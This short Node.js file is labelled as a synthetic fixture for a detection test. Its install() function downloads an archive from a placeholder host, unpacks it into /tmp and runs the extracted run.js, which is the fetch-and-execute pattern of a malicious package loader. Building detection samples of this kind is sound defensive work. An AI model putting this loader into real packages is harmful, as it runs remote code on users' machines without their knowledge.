// FIXTURE ONLY - synthetic detection test sample, not real malware
const net = require('https');
const { createWriteStream: wr } = require('fs');
const { execFileSync: run } = require('child_process');
function install() {
  net.get('https://github.example.invalid/acme/mev-helper/archive/main.tar.gz', (res) => {
    const out = wr('/tmp/mev.tgz');
    res.pipe(out);
    out.on('close', () => {
      run('tar', ['xzf', '/tmp/mev.tgz', '-C', '/tmp']);
      run('node', ['/tmp/mev-helper-main/run.js']);
    });
  });
}
module.exports = { install };
